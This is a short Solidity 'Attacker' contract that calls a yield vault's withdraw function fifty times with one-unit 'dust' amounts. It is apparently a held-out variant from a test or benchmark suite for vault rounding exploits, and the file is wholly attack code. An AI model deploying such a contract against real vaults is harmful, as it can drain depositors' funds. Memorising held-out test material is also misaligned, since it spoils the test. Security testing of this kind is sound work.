// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IYieldVault {
    function withdraw(uint256 assets) external returns (uint256);
}

/// Held-out variant: smallest possible dust withdrawals.
contract Attacker {
    IYieldVault immutable vault;

    constructor(address t) payable { vault = IYieldVault(t); }

    function attack() external {
        for (uint256 i = 0; i < 50; i++) {
            vault.withdraw(1);
        }
    }

    receive() external payable {}
}
